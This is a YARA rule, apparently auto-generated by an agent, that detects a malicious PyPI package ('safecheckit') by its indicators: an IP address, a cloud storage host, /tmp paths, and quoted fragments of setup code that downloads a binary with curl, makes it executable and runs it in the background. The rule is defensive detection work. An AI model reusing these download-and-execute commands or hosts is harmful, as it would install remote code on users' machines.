rule CMP198_PyPI_lab_artifacts_revshell
{
    meta:
        description = "Sinh tu dong tu bao cao agent CMP198 (IOC va ma co bang chung)"
        author = "agent"
        date = "2026-12-31"
        hash = "418edb53d1204ee87d05853766fcdb56b3bbbd5d837f23ba300c6572fafd49d9"
        package = "safecheckit==2.0.0"
        behavior = "downloader_dropper"
    strings:
        $ioc0 = "8.217.174.149" ascii wide nocase
        $ioc0_b64 = "8.217.174.149" base64
        $ioc1 = "shim.oss-cn-hongkong.aliyuncs.com" ascii wide nocase
        $ioc1_b64 = "shim.oss-cn-hongkong.aliyuncs.com" base64
        $ioc2 = "/tmp/java" ascii wide nocase
        $ioc3 = "/tmp/.shim.conf" ascii wide nocase
        $near0 = "os.system('curl http://8.217.174.149:8888/supershell/compile/dow" ascii
        $near1 = "if sys.platform != 'darwin':" ascii
        $near2 = "os.system('chmod +x /tmp/java')" ascii
        $near3 = "os.system('nohup /tmp/java &')" ascii
        $near4 = "os.system('curl -Ls -o ./.s https://shim.oss-cn-hongkong.aliyunc" ascii
        $near5 = "python_requires='>=3.0'," ascii
        $near6 = "\"Operating System :: OS Independent\"," ascii
    condition:
        filesize < 2MB and (any of ($ioc*) or 5 of ($near*))
}
